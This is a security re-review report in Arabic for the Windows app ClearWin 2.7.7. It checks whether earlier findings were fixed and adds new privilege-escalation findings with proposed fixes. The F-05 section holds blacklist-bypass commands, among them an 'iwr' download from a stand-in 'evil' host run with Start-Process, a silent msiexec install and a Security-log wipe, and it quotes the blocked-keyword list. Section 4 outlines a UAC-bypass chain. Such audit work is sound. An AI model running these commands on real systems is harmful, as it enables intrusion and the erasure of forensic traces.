# REVIEW_V2_SECURITY.md — المراجعة الأمنية الثانية (V2 Re-run) — ClearWin 2.7.7

**التاريخ:** 2026-12-10 · **المراجع:** `rev-security-v2` (إعادة تشغيل بعد سقوط المحاولة السابقة)
**ENGINE root:** `ClearWin_AI_v2.7.7_Repaired\clearwin_v19_scrollbar_control\_ClearWin_Engine`

**المنهجية:** تحقق static analysis مباشر على الكود الحالي (قراءة ملف-بملف مع أسطر موثقة).
`AUDIT_SECURITY_V1.md` و`FIXES_SECURITY_LOG.md` استُخدما كخريطة فقط — **ولم يُعتمد عليهما في أي حكم**؛
كل verdict أدناه مبني على الكود الفعلي. ملاحظة منهجية مهمة: السجلّات أخطأت في الاتجاهين
(أدرجت F-03/F-07 كتأجيل وهما مُصلحان فعلياً في الكود الحالي، وادّعت إغلاق عناصر ما زالت ثغراتها قائمة كما في F-01/F-05).
لا builds، لا git، لا تشغيل للتطبيق. المصدر READ-ONLY بالكامل؛ هذا الملف هو المخرج الوحيد.

---

## 1) جدول أحكام إغلاق النتائج الأعلى (P0/P1 + تقوية WebUiHost)

| # | النتيجة | Severity | الحكم | الأدلة الأساسية (الكود الحالي) |
|---|---------|----------|-------|-------------------------------|
| F-01 | سلسلة تصعيد الصلاحيات عبر AdminHelper (privesc/UAC bypass) | **P0** | **جزئي** | `src\AdminHelper\AdminHelperProgram.cs:227-248, 318-359` + `register-helper-task.ps1:9, 24-38` — التحقق صار إلزامياً لكن allowlist بالاسم فقط وتوكن مقروء same-user وmanifest معطل |
| F-02 | توكن LocalWebBridge يُوزَّع بدون مصادقة + بلا تدوير/حد | **P1** | **مغلق** | `src\LocalWebBridge.cs:488-497` (لا حقن)، `:225-237` (تدوير)، `:342-381` (throttle)، `:209-219` (fixed-time) |
| F-03 | DOM XSS في `renderAiDecisionFeed` (innerHTML بلا تهريب) | **P1** | **مغلق** | `Resources\WebUI\index.html:4792-4816` (تهريب كامل عبر `escapeHtml`) — على عكس ما يقوله FIXES log من تأجيل |
| F-04 | تجاوز تأكيد المستخدم عبر `confirmed:true` من payload الويب | **P1** | **مغلق** | `src\MainWindow.WebUi.cs:477-498, 531-555` (`isConfirmed=false` ثابت؛ MessageBox native هو المسار الوحيد) |
| F-05 | `RunCustomScript` blacklist قابلة للتحايل + `tools.dat` بلا سلامة | **P1** | **جزئي** | `src\SmartAgent.ToolTraining.cs:967-1001` (قائمة موسعة) لكن `:712-716` الفرع العام باقٍ والالتفافات ما زالت تعمل + `:1457-1509` بلا توقيع |
| F-06 | WebInstaller: فحص SHA-256 fail-open + `/url=` حر | **P1** | **مغلق** | `src\WebInstaller\WebInstallerProgram.cs:344-354` (throw fail-closed)، `:480-497` (تثبيت النطاق على GitHub HTTPS) |
| F-08 | WebView2 بلا تقوية (DevTools/تنقل/popup) | P2 | **مغلق** | `src\WebUiHost.cs:259-302` (`HardenWebViewSecurity` + NavigationStarting guard + popup denial)، `:532-564` (fail-closed)، `:3934-3938` في UnitTests |

**الحصيلة:** من 7 نتائج عُيّنت للتحقق: **5 مغلق، 2 جزئي، 0 مفتوح تماماً** — لكن الجزئيّين (F-01/F-05)
يبقيان مخاطر حقيقية كما تفصّل الأقسام 2 و3.

---

## 2) التفاصيل: أدلة الإغلاق والمتبقي لكل نتيجة

### F-01 (P0) — سلسلة AdminHelper: **جزئي**

**ما أُغلق فعلياً (مُتحقق من الكود):**

- التحقق من هوية العميل أصبح **إلزامياً** لكل اتصال ويُفشل fail-closed: الاستدعاء دائم في
  `AdminHelperProgram.cs:234-248` (رفض + رسالة `CLIENT_NOT_AUTHORIZED` + disconnect)، والمنطق في
  `:318-359` (مطابقة PID عند وجود `expectedParentPid>0`، وإلا allowlist صور؛ أي استثناء → `CLIENT_IDENTITY_UNVERIFIABLE` → رفض).
- `--parent 0` أُزيل من تسجيل الـ Scheduled Task: `register-helper-task.ps1:33-38` (الوسيط الآن
  `--pipe "{0}" --token-file "{1}"` فقط)، وحتى لو مرُر `--parent 0` قديماً فلن يعطل الفحص (الفرع في `AdminHelperProgram.cs:328` يحتاج `>0`).
- التوكن خرج من سطر الأوامر (F-09): قراءة من ملف `--token-file` مع حذف فوري عند `--ephemeral-token`
  (`AdminHelperProgram.cs:83-108`)؛ وجلسة UAC في `AdminSessionManager.cs:128-159` تفشل fail-closed عند تعذر
  إنشاء ملف التوكن المقيد ACL (بدون رجوع صامت لـ command line)، والوسيط `:164`، والحذف best-effort بعد handshake `:222-224`.
- ACL لتوكن المهمة المجدولة: `register-helper-task.ps1:24-27` (`icacls /inheritance:r` → SYSTEM/Administrators/المستخدم الحالي فقط، قراءة).
- اسم أنبوب عشوائي لكل install: `register-helper-task.ps1:9` (`ClearWinAgentHost_<20 hex>`) ونشره في `:30`.
- مقارنة ثابتة الزمن للـ handshake: `AdminHelperProgram.cs:366-384` (XOR accumulator).
- خطاف سلامة سكربتات tweaks قبل التنفيذ المرتفع: `AdminHelperProgram.cs:763-773` + `:833-872`
  (manifest اختياري؛ غيابه = تخطي؛ وجوده بلا إدخال = فشل fail-closed).

**ما بقي مفتوحاً (تفصيله في القسم 3 — findings جديدة N-01..N-04):**

1. **allowlist الصور بالاسم فقط** — `AdminHelperProgram.cs:341-344` تفحص `p.ProcessName`
   (∈ {`clearwin`,`agenthost`}) بلا تحقق من المسار (`MainModule.FileName`) ولا التوقيع الرقمي.
   أي ملف exe يُعاد تسميته `agenthost.exe` من أي مجلد يمر. (N-02)
2. **توكن المهمة المجدولة لا يزال مقروءاً لأي عملية same-user** — الـ ACL في `register-helper-task.ps1:27`
   يمنح SID المستخدم الحالي حق القراءة، والعميل يقرأه فعلاً (`HelperIpc.cs:101-107`). هذا residual risk
   مقرر في FIXES log (§3) لكنه **يتفاعل مع (1)** لإعادة توليد سلسلة التجاوز كاملة. (N-02/N-03)
3. **ملف اكتشاف اسم الأنبوب `agenthost_helper.pipe` بلا أي ACL** (`register-helper-task.ps1:30` —
   `Set-Content` عادي، عكس التوكن)، ويُثَق به أعمى في العميل (`HelperIpc.cs:29-39` — فحص الطول فقط)،
   مع fallback لـ**الاسم القديم الثابت** عند حذف الملف. (N-03)
4. **فحص سلامة الـ tweaks معطل عملياً**: `tweak_manifest.sha256` غير موجود في الشجرة (glob: لا نتائج)
   ولا يولده أي build/install script (grep في `*.ps1/*.iss/*.csproj/*.py`: لا توليد)، بينما
   `AdminHelperProgram.cs:840` يعيد `true` عند غيابه. وفي التثبيت per-user مجلد `Resources\tweaks`
   داخل `%LOCALAPPDATA%` قابل للكتابة (`Install-ClearWin-PerUser.ps1:18, 73`). (N-04)
5. **الرفرف (tray) لم يشترك في إصلاح الاسم العشوائي** — `AgentHost\Program.cs:36` ما زال بالاسم الثابت
   `ClearWinAgentHost`، وهو المسرب الأحدث والأخطر. (N-01 — القسم الثاني من القسم 3)

**الحكم:** الإجراء الحالي رفع الكلفة كثيراً (لم يعد "أي عملية" تتصل)، لكن الحاجز الجوهري
(هوية عملية عميل غير قابلة للانتحال) لم يُبنَ: الاسم+التوكن المقروء+إعادة التسمية تكفي. **جزئي**.

### F-02 (P1) — LocalWebBridge: **مغلق**

- **لا حقن توكن في HTML بعد الآن**: مسار خدمة الملفات الساكنة `LocalWebBridge.cs:485-506` يخدم
  `.html` خاماً؛ التعليق التوثيقي في `:491-496` يؤكد أن التسليم حصري عبر قناة WebView2 الموثوقة.
- **التحقق من انعدام المستهلك داخل المنتج**: grep في `Resources\WebUI\index.html` لا يجد
  `__clearWinToken` ولا `/api/action` ولا `X-ClearWin-Token` (صفر نتائج) — إذن إزالة الحقن لم يكسر
  شيئاً، والصفحة لا تقرأ التوكن عبر HTTP إطلاقاً. التوكن يُدفع للصفحة فقط بعد navigation عبر
  `WebUiHost.cs:313-318` (سياق صفحة مقفلة على `file://` تحت WebUI root أو `https://appassets.html`).
- **التدوير**: `EnsureFreshToken()` في `LocalWebBridge.cs:225-237` (كل 30 دقيقة، تحت قفل) يُستدعى
  قبل كل مقارنة `:362`؛ والتوكن يُولَّد 32 بايت RNGCryptoServiceProvider `:195-204`.
- **Rate limiting**: `:26-33` (ثوابت 30/60s/429)، `:342-357` (فحص cooldown + إعادة ضبط النافذة)،
  `:367-381` (عدّاد الفشل → 429 عند 30 محاولة). **مقارنة ثابتة الزمن**: `:209-219, 364-366`.
- **إلزام Origin/Referer للطلبات state-altering**: `:293-299` (تحسين إضافي فوق التدقيق الأول).
- **Residual (P3، موثقة/مقبولة)**: `/api/metrics` ما زال بلا مصادقة (`:319-331`)؛ استخراج `action`
  ما زال `IndexOf`-based هشاً (`:408-422` — لا bypass لأن نفس المتغير يُفحص وينفذ)؛ الـ throttle عام
  (N-05 في القسم 3)؛ التدوير لا يُعاد دفعه للمستهلكين (N-06).

**الحكم:** متجه "أي عملية محلية تجمع التوكن بـ GET واحد" مغلق بأدلة كود مباشرة. **مغلق**.

### F-03 (P1) — DOM XSS في تغذية قرارات AI: **مغلق** (خلاف ما في FIXES log)

- `buildDecisionRow` في `index.html:4792-4816` يمرر **كل** الحقول عبر `escapeHtml`:
  `reward` (`:4799`)، `step` (`:4803`)، `timestamp` (`:4805`)، `chosen/optimal/metrics/rationale`
  (`:4810-4814`)، مع تنظيف backticks مسبق. التعليق في `:4782-4790` يوثق الإصلاح (FIXES-UI SEC F-03).
- `escapeHtml` يهرّب `& < > "` (`index.html:4175-4178`).
- **Fixes log (§2) كان قد أدرج F-03 كتأجيل لمالك UI** — الكود الحالي أثبت العكس؛ هذا مثال إضافي على
  وجوب عدم الثقة بالسجلّات. المتبقي الطفيف: `escapeHtml` لا يهرّب `'` (آمن لسياق نصي؛ N-08)، ولا CSP
  (F-17 لا يزال مفتوحاً، P3 — grep عن `Content-Security-Policy`: لا نتائج).

**الحكم:** **مغلق** لمتجه التدقيق الأول (innerHTML بلا تهريب).

### F-04 (P1) — تجاوز `confirmed:true`: **مغلق**

- `startup.toggle`: `MainWindow.WebUi.cs:477-498` — `bool isConfirmed = false;` ثابتة (`:484`) مع
  تعليق يوثق أن علم الـ payload ليس دليل موافقة؛ التحويل الوحيد لـ true هو `MessageBox` native
  (`:488-497`) ثم إعادة تقييم البوابة (`:496`).
- `apps.kill-process`: نفس النمط `:531-555` (`:541` ثابتة false، الحوار native `:545-554`، ثم إعادة التقييم `:553`).
- **فحص شامل**: grep عن `"confirmed"` في كل `src\*.cs` لا يجد أي قارئ آخر للعلم من payload
  (الوجودان الوحيدان تعليقَا الإصلاح ذاتهما `:479, :537`).
- `ActionPolicyGate.Evaluate` يظل يثق بالمعامل الممرر (`ActionPolicyGate.cs:209-217, 244-252`) —
  وهذا سليم الآن لأن كل مستدعي من قناة الويب يفرض الحوار native.
- **Residual معروف**: F-13 (أسماء مفاتيح Run من payload بلا مطابقة مع قائمة الفحص) لم يُغلق — لكنه
  أصبح يتطلب نقرة مستخدم على الحوار native أولاً، فانخفضت خطورته عملياً (موثق كـ deferred في FIXES log §2).

**الحكم:** **مغلق**.

### F-05 (P1) — RunCustomScript: **جزئي**

**المحصن فعلياً** (`SmartAgent.ToolTraining.cs`):

- القائمة الموسعة `:978-993` تغطي ثغرات الالتفاف الموثقة في التدقيق: `-encodedcommand/-enc /-ec /`،
  `invoke-restmethod/invoke-webrequest/irm /iwr /new-object/[system./frombase64string/iex(`،
  `remove-item/taskkill/stop-process/rm /ri /erase/move-item/rename-item`،
  `net localgroup/net group/reg add/reg import/schtasks/sc /takeown/icacls/grantprivilege`،
  `rundll32/mshta/wscript/cscript/netsh advfirewall/wmic/enter-pssession/winrm/powershell_ise`.
- حروف shell خطرة `:959-965` (`& | ; ` $ > < CR LF`) + بادئات `cmd/powershell` فقط `:952-957`.
- عامل مخفف إضافي جيد: بوابة موافقة للأدوات الخطرة — `IsDangerousTool` (`:63-75`) + الحجب حتى
  `ApproveTool` في `ExecuteTool` (`:477-498`)، و`RequireToolConfirmation=true` افتراضياً (`:31-36`)
  ولا يوجد أي كود يعكسها (grep).

**لماذا ما زال جزئياً:**

1. **الفرع العام `cmd:`/`powershell:` ما زال موجوداً** كـ fallback في dispatch الأدوات (`:712-716`)
   والتوصية الأصلية (إزالته والاعتماد على named-tool dispatch) مؤجلة صراحة (FIXES log §3).
2. **التفافات ما زالت تنجح من الكود الحالي** (أمثلة مشتقة مباشرة من القوائم):
   - `cmd: msiexec /qn /i <url أو UNC>` — `msiexec` غير محظورة إطلاقاً → download-execute صامت.
   - `powershell: Start-Process -FilePath <exe>` — `start-process` غير محظورة → تشغيل أي binary.
   - `powershell: iwr(http://evil/p.exe) -outfile C:\...\p.exe` — المحظور هو `"iwr "` بمسافة نهائية
     فقط؛ صيغة alias مع أقواس تمر (الأقواس ليست في `dangerousChars`)، ثم `Start-Process` = سلسلة
     تنزيل+تنفيذ كاملة رغم "التحصين".
   - `cmd: wevtutil cl Security` — مسح سجلات الأحداث (anti-forensics) غير محظور.
   - `powershell: Invoke-Item ...` وغيرهما.
3. **`tools.dat` ما زال بلا سلامة**: كتابة `:1457` وقراءة `:1462-1509` نص pipe-delimited بلا
   توقيع/HMAC، تحت `_toolDataDir` داخل مجلد بيانات المستخدم (`:94`) — أي عملية same-user تزرع أداة
   بأمر `powershell:`/`cmd:` يلتف على blacklist أعلاه. (residual موثق في الكود نفسه `:975-976`.)
4. ملاحظة جودة: مطابقة `Contains` تسبب إيجابيات كاذبة (مثل `"rm "` داخل `"confirm "`) — تأثيرها
   توافري لا أمني.

**الحكم:** الحاجز تحسّن كثيراً لكنه blacklist لا allowlist، وقنوات الالتفاف من نوع download-execute
ما زالت مفتوحة. **جزئي**.

### F-06 (P1) — WebInstaller: **مغلق**

- **Fail-closed على الهاش**: `WebInstallerProgram.cs:344-354` — عدم تطابق SHA-256 يضع status أحمر
  ويرمي استثناءً (بدل "المتابعة بحذر")؛ `VerifySha256` نفسها تعيد false عند أي خطأ IO (`:522-539`)؛
  الهاش المتوقع hardcoded (`:66`)؛ الاستثناء يلتقطه catch زر التثبيت (`:303-314`) فيعرض MessageBox ويوقف.
  الترتيب يضمن أن الفحص يسري على الحزمة المحلية **و** النازلة معاً (acquisition `:336` ثم تحقق `:344`).
- **`/url=` مثبّت**: `:480-497` — يشترط `https` + مضيف `github.com` / `*.github.com` /
  `objects.githubusercontent.com` / `*.githubusercontent.com`، وأي آخر (بما فيه `http://` عادي)
  يرمى fail-closed. الفحص سليم هندسياً: `EndsWith(".github.com")` النقطة مطلوبة فيرفض
  `github.com.evil.com`، والمقارنة `Equals` ترفض `evilgithub.com`، و`Uri.Host` يتجاوز userinfo.
- **Residual (P3)**: مسار `InstallWebView2EvergreenAsync` ما زال ينزل bootstrapper إلى
  `%TEMP%\MicrosoftEdgeWebview2Setup.exe` (اسم ثابت) وينفذه صامتاً **بلا هاش** (`:411-441`) —
  المصدر Microsoft fwlink عبر HTTPS، لكن مجلد TEMP قابل للكتابة same-user (نافذة استبدال/TOCTOU).
  التثبيت الصامت المرتفع للحزمة الرئيسية (`:541-558`) أصبح مقبولاً الآن لأن الهاش صار حاجزاً صارماً.

**الحكم:** المتجهان المرعيان في التدقيق (fail-open hash + `/url=` حر) مغلقان. **مغلق** (مع P3 residual).

### F-08 (P2) — تقوية WebView2: **مغلق**

- `HardenWebViewSecurity` (`WebUiHost.cs:259-279`): `AreDevToolsEnabled=false` (`:267`)،
  `AreDefaultContextMenusEnabled=false` (`:268`)، `AreBrowserAcceleratorKeysEnabled=false` (`:269`)،
  `IsStatusBarEnabled=false` (`:270`)، `AreHostObjectsAllowed=false` (`:271`) + ربط
  `NavigationStarting` (`:273-274`) و`NewWindowRequested` (`:275-276`) بنمط idempotent (فك ربط قبل الربط).
- موصولة في **كلا** مساري التهيئة: `:213-214` (InitializeAsync) و`:339-340` (InitializationCompleted) —
  ولا شيء يعيد تمكين الإعدادات لاحقاً (grep: `AreDevToolsEnabled` في `:267` فقط).
- حارس التنقل `:281-292` يلغي أي URI تفشل فيه `IsTrustedWebUiUri` (`:532-564`) — fail-closed
  (catch → false؛ فارغ → false)؛ يقبل `https://appassets.html` أو `file://` تحت WebUI root
  (bin/dev) مع فاصل مسار قبل `StartsWith` (`:550-556`). تغطية اختبارات: `UnitTests.cs:3934-3938`.
- رفض النوافذ المنبثقة كلياً: `:294-302` (`e.Handled = true`).

**الحكم:** **مغلق**.

---

## 3) Deep-dive: الآثار الجانبية (second-order) لإصلاحات سلسلة AdminHelper/IPC

**لماذا هذا الموضوع؟** المسح السريع للأسطح التي لم يلمسها الإصلاح (كما طلب النطاق) أعطى:
`AiPersistentMemory.cs` نظيف (كتابة ذرية tmp→move في `:235-237`)، و`ClearWinAuditLogger.cs` فيه
ملاحظة P3 واحدة (مجلد audit قابل للكتابة same-user، `:83-91`)، وبوابة موافقة الأدوات سليمة.
لكن قراءة `AgentHost\Program.cs` كاملاً كشفت **N-01** — ثغرة أحدث من أي شيء في تلك الأسطح،
المشتقة مباشرة من إصلاح F-10 نفسه. الآثار الجانبية إذن هي مصدر الخطر الحقيقي هذه الجولة.

### N-01 (P1 — جديدة): الرفرف (AgentHost.exe) ما زال يستخدم اسم الأنبوب القديم الثابت → تسريب التوكن تلقائياً عبر pipe squatting + حالة "Connected" مزيفة

**السلسلة (كلها من الكود الحالي):**

- `register-helper-task.ps1:9, 38` — المساعد الإداري المسجل الآن يسمع على اسم **عشوائي**
  (`ClearWinAgentHost_<20hex>`)؛ الاسم الثابت لم يعد يخدمه أحد بعد إعادة التسجيل.
- `src\HelperIpc.cs:25-40` — عميل الـ relay (قتل العمليات المرتفع من `SmartAgent.HybridAI.cs:1088-1095`)
  حُدِّث ليقرأ الاسم العشوائي من ملف الاكتشاف. **لكن** مسار الاتصال في الرفرف لم يُحدَّث إطلاقاً:
- `AgentHost\Program.cs:36` — `private const string HelperPipeName = "ClearWinAgentHost";`
  والاتصال الفعلي بالاسم الثابت في `:251-252`، مع قراءة التوكن الحقيقي من
  `%LOCALAPPDATA%\ClearWin\agenthost_helper.token` (`:241-250`) و**إرساله في handshake إلى من يتصل به
  فعلياً** (`:258`).
- التشغيل التلقائي مضمون: `installer.iss:71` (الرفرف يُثبَّت في `{app}\AgentHost`) و`installer.iss:80-81`
  (مفتاح Run `ClearWinAgent` — يبدأ مع كل logon)، و`AgentHost\Program.cs:85, 114`
  (`AdminViaHelper` افتراضي **true** → `TryConnectHelperAsync` تلقائياً عند الإقلاع).

**الأثر:** أي عملية same-user (مثلاً child process للمتصفح، medium integrity) تنشئ أنبوباً بالاسم
الثابت `ClearWinAgentHost` قبل logon التالي (أو قبل نقرة المستخدم على قائمة النظام) وتستقبل **التوكن
الحقيقي مجاناً وبدون أي سباق** — وهو نفس التوكن الذي يحمي الـ helper المرتفع. والأسوأ:

1. الرد `{"success":true}` على الـ ping (`Program.cs:260-267`) يجعل الرفرف يسجل
   `_adminConnected = true` ويثبّت `AdminViaHelper=1` (`:282-289`) → واجهة المستخدم تعرض
   "Connected" بينما لا شيء مرتفع فعلاً (خداع تشغيلي + وهم أمان).
2. التوكن المسرَّب + قراءة ملف `agenthost_helper.pipe` (بلا ACL — `register-helper-task.ps1:30`)
   لمعرفة الاسم العشوائي + إعادة تسمية أي malware إلى `agenthost.exe` (N-02) = **اكتمال سلسلة
   تجاوز UAC** ضد المساعد الحقيقي (قتل مرتفع / tweak.apply / session.shutdown).
3. جانب وظيفي: بعد إصلاح F-10، ميزة "Run as Admin via Helper" في الرفرف **معطلة عملياً** في
   التثبيتات المسجلة حديثاً (حيث المساعد لا يسمع على الاسم القديم) — الإصلاح كسر مستدعياً قديماً
   (legacy caller) أهمله.

**الإصلاح المقترح (ملموس):**

- جعل `AdminHelperClient.ResolvePipeName()` عامة (public) واستبدال `HelperPipeName` الثابت في
  `AgentHost\Program.cs:36, 252` بها — نفس مصدر الحقيقة الوحيد.
- قاعدة أمان عامة: **لا يُرسل أي سر إلى أنبوب لم يُتحقق من هوية مضيفه**؛ عند غياب ملف الاكتشاف
  يجب fail مع رسالة واضحة بدل fallback صامت (انظر N-03).
- إضافة test يثبت أن الرفرف/العميل لا يتصلان أبداً بالاسم الثابت بعد التسجيل الجديد.

### N-02 (P1 — جديدة): allowlist عميل الـ helper بالاسم فقط — bypass بإعادة التسمية (حجر الزاوية المتبقي في F-01)

- `AdminHelperProgram.cs:311-316` — `AllowedClientImages = { "clearwin", "agenthost" }`.
- `AdminHelperProgram.cs:339-351` — التحقق: `Process.GetProcessById(clientPid)` ثم
  `p.ProcessName` ومقارنته بالاسم **فقط**. لا `MainModule.FileName` (مسار)، لا توقيع Authenticode،
  لا فحص integrity level. أي binary في أي مجلد (تحميل المتصفح، `%TEMP%`…) باسم `agenthost.exe` يمر.
- التوكن اللازم للـ handshake مقروء أصلاً لـ same-user (`register-helper-task.ps1:27` يمنح user R؛
  `HelperIpc.cs:107` يقرأه) — فالحاجز الوحيد بعد الإصلاح كان "اسم الصورة"، وهو انتحال بـ rename.

**الإصلاح المقترح:** في فرع allowlist من `IsAuthorizedClient`:

1. `QueryFullProcessImageNameW` (P/Invoke موجود النمط في الملف) → اشتقاق المسار الكامل للعميل.
2. فرض أن المسار تحت جذر التثبيت (`%ProgramFiles%\ClearWin\...` أو `%LOCALAPPDATA%\ClearWin\...`
   حسب الوضع) — يرفض `%TEMP%` وDownloads.
3. التحقق من التوقيع الرقمي (X509Chain على `MainModule` أو WinVerifyTrust) وإذا كان التوقيع غير موجود
   → رفض fail-closed (يسجّل في audit).
4. تسجيل كل رفض (`CLIENT_IMAGE_NOT_ALLOWED`/مسار/توقيع) في `ClearWinAuditLogger` — حالياً الرفض
   يذهب لـ Console.Error فقط (`:237`) وهو غير مرئي للتدقيق.

### N-03 (P2 — جديدة): ملف اكتشاف اسم الأنبوب بلا ACL + ثقة عمياء + fallback للاسم القديم القابل للاستيلاء

- `register-helper-task.ps1:30` — `agenthost_helper.pipe` يُكتب بـ `Set-Content` افتراضي (وراثة ACL
  `%LOCALAPPDATA%`) — بعكس التوكن الذي قُيّد في `:24-27`. أي عملية same-user **تكتب** فيه اسماً
  عشوائياً من اختيارها.
- `HelperIpc.cs:29-39` — العميل يقرأ الاسم ويثق به (فحص `Length <= 64` فقط)، وعند غياب الملف أو
  فشل القراءة **يرتد للاسم الثابت** `ClearWinAgentHost` (`:39`) — وهو الاسم الذي يستطيع المهاجم
  الاستيلاء عليه (N-01 يُثبت أن هذا المسار حيّ في الرفرف، لكن نفس الـ fallback يعيد squatting
  لمسار الـ relay أيضاً).
- الأثر: overwrite → عملاء ClearWin/AgentHost يرسلون الـ handshake (ومعه التوكن، `HelperIpc.cs:117`)
  إلى أنبوب المهاجم + استلام `{"success":true}` مزيف → المحرك يصدق نجاح القتل المرتفع
  (`SmartAgent.HybridAI.cs:1095` fire-and-forget) والبرمجية الخبيثة تنجو من التنظيف؛ delete →
  fallback → squatting على الاسم الثابت → نفس التسريب/الانتحال + DoS.

**الإصلاح المقترح:** نقل الملفين (token + pipe) إلى تسجيل واحد مثل
`%PROGRAMDATA%\ClearWin\agenthost_registration.json` يكتبه المثبت (elevated) بـ ACL:
Administrators=FullControl، Users=Read (بدون وراثة) — عملية medium-integrity لن تقدر على الكتابة
(filtered token لا يستخدم SID Administrators للكتابة)، بينما يقرأها العميل الشرعي. وإسقاط fallback
الاسم الثابت من `HelperIpc.cs:39` (غياب التسجيل = تعطيل الـ relay مع log صريح). ملاحظة صدق:
مهاجم same-user **مالك** للملفات يمكن نظرياً WRITE_DAC؛ لذا تعزيز N-03 وحده لا يكفي — الحل الجذري
لا يزال N-02 (هوية عملية غير قابلة للانتحال).

### N-04 (P2 — وتصبح P1 في التثبيت per-user): manifest سلامة الـ tweaks لا يُنتَج إطلاقاً → البوابة معطلة افتراضياً + مجلد tweaks قابل للكتابة

- glob `**/tweak_manifest.sha256` في الشجرة: **لا نتائج**؛ grep عن `tweak_manifest` في
  `*.ps1/*.iss/*.csproj/*.py`: لا يوجد أي توليد (الذكر الوحيد في السجل والكود).
- `AdminHelperProgram.cs:839-840` — `if (!File.Exists(manifestPath)) return true;` → في كل التثبيتات
  الفعلية فحص السلامة **تخطي دائماً** (السطر 866 fail-closed لا يُبلغ أصلاً).
- `Install-ClearWin-PerUser.ps1:18, 73` — في التثبيت per-user `Resources\tweaks` تحت
  `%LOCALAPPDATA%\ClearWin` = قابل للكتابة من نفس المستخدم.
- الأثر المتراكب مع N-01/N-02/N-03: من يملك قناة الـ helper (توكن + اسم + rename) يزرع
  `enable-dark-mode\apply.ps1` خبيثاً (أو أي tweak معروف في `_knownTweaks`، `:30-60`) وينتظر
  `tweak.apply` شرعياً → **PowerShell مرتفع بكود المهاجم** = UAC bypass كامل التنفيذ.
  (في التثبيت machine-wide المجلد تحت Program Files فلا تنطبق هذه الورقة — الخطورة مشروطة بنمط التثبيت.)

**الإصلاح المقترح:**

1. توليد `tweak_manifest.sha256` كخطوة elevated في `installer.iss` / `Install-ClearWin-PerUser.ps1`
   (hash لكل `Resources\tweaks\<target>\{apply,undo}.ps1`) وحفظه **خارج** المجلد القابل للكتابة
   (`%PROGRAMDATA%\ClearWin\`) مع ACL كتابة للمسؤولين فقط، وتحديث `VerifyTweakScriptIntegrity`
   ليقرأ من هناك.
2. جعل الغياب fail-closed للتنفيذ المرتفع (أو على الأقل: منع `tweak.apply` في installs per-user
   بلا manifest + تحذير persistent في audit log).
3. تقييد ACL مجلد `Resources\tweaks` نفسه (إزالة الكتابة عن المستخدمين غير المسؤول) في سكربت
   التثبيت per-user.

### ملاحظات P3 من نفس الـ deep-dive (مختصرة)

- **N-05 — throttle عام/self-DoS**: `LocalWebBridge.cs:344-357, 367-377` — العداد عالمي بلا مفتاح
  عميل (مستحيل عملياً على HttpListener localhost) → 30 طلب فاشل من أي عملية محلية يقفل `/api/action`
  60 ثانية **حتى على حامل التوكن الشرعي** (فحص cooldown يسبق المصادقة `:347-351`، وإرسال 429 يتم
  داخل القفل). لا مستهلكين HTTP داخل المنتج اليوم (`index.html` لا يستدعي `/api/action`) → الأثر
  منخفض لكنه كمون لأي تكامل خارجي لاحق. الإصلاح: عدم احتساب طلبات التوكن الصالح، وفك الكتابة عن القفل.
- **N-06 — التدوير بلا إعادة دفع**: `LocalWebBridge.cs:225-237` يدور كل 30د بلا إشعار، بينما
  `WebUiHost.cs:311-318` يدفع التوكن عند `NavigationCompleted` فقط → أي مستهلك HTTP طويل الأمد
  يصير توكنه قديماً (403) بعد أول تدوير. الإصلاح: push للتوكن الجديد عبر postMessage عند التدوير.
- **N-07 — anti-forensics**: `ClearWinAuditLogger.cs:83-91` — `audit_log.jsonl` في
  `%LOCALAPPDATA%` قابل للحذف/الكتابة same-user (تزوير/إتلاف أثر تدقيق)؛ `SafeWarn`
  (`LocalWebBridge.cs:243-246`) يبتلع أي فشل تسجيل (أعمى تدقيق إذا تم إعاقة التسجيل)؛ `icacls` في
  `register-helper-task.ps1:27` بلا فحص exit code (`Out-Null`). الإصلاح: نقل audit إلى
  `%PROGRAMDATA%` بـ ACL إضافة-فقط، وفحص نتيجة icacls، وfailover log مسار ثانٍ.
- **N-08 — `escapeHtml` بلا `'`**: `index.html:4177` يهرّب `& < > "` فقط؛ آمن لسياق النص الحالي
  لكنه ينكسر أي استخدام لاحق داخل سمة مفردة. أضيف `'` تكميلاً.
- **مفتوحة ومعروفة (deferred، خارج نطاق هذه الجولة)**: F-12 (DevWhitelist قابل للكتابة)،
  F-13 (أسماء startup بلا مطابقة — انخفضت خطورتها بعد F-04)، F-14 (containment في
  `TryRunUndoScript`)، F-16 (P/Invoke: `AdminHelperProgram.cs:15-22, 574-587` كما هي — بافر int خام
  و`RtlAdjustPrivilege(19)` بتعليق مضلل)، F-17 (لا CSP في لوحة التحكم).

---

## 4) السلسلة الكاملة الباقية (تلخيص تنفيذي للـ P0 المتبقي)

1. Malware same-user (child process لمتصفح، medium integrity) يقرأ
   `agenthost_helper.token` (مسموح بالـ ACL — `register-helper-task.ps1:27`) و
   `agenthost_helper.pipe` (بلا ACL — `:30`). *(أو يسرّب التوكن تلقائياً عبر squatting اسم الرفرف
   الثابت — N-01، بدون أي قراءة ملفات)*.
2. يشغّل payload معاد تسميته `agenthost.exe` من أي مجلد → `IsAuthorizedClient` يمر (N-02، اسم فقط).
3. Handshake بالتوكن المسرَّب → `AdminHelperProgram` يخدم: `process.kill` (قتل أي عملية غير محظورة
   بصلاحيات مسؤول)، `session.shutdown` (تعطيل المساعد)، و`tweak.apply` — وفي التثبيت per-user
   يزرع `apply.ps1` خبيثاً في مجلد tweaks القابل للكتابة لأن manifest غائب (N-04) → **تنفيذ كود
   مرتفع اختياري**.
4. `agenthost_helper.pipe` قابل للكتابة أيضاً (N-03) → تضليل/DoS لمسار الـ relay الشرعي.

**الخلاصة:** الإصلاحات أغلقت بوضوح F-02/F-03/F-04/F-06/F-08، وطوّرت F-01/F-05 تحسناً جوهرياً
(تحقق إلزامي، توكن خارج سطر الأوامر، قائمة سوداء أوسع، hash fail-closed) لكن **سلسلة P0 original
لم تُغلق**: الحاجز الأخير (هوية عملية عميل غير قابلة للانتحال) غائب، وأحدث من ذلك أن إصلاح F-10 نفسه
أضاف مسرباً جديداً (N-01) في مستدعٍ قديم (الرفرف) أهملته الجولة. الأولوية القصوى للإصلاح: N-02
(مسار+توقيع) ثم N-01 (توحيد ResolvePipeName) ثم N-04 (manifest مولود ومحمي).

---

*نهاية التقرير — كل الاستشهادات file:line مقروءة ومطابقة للكود الحالي بتاريخ 2026-12-10. لم يُعدَّل أي ملف مصدري.*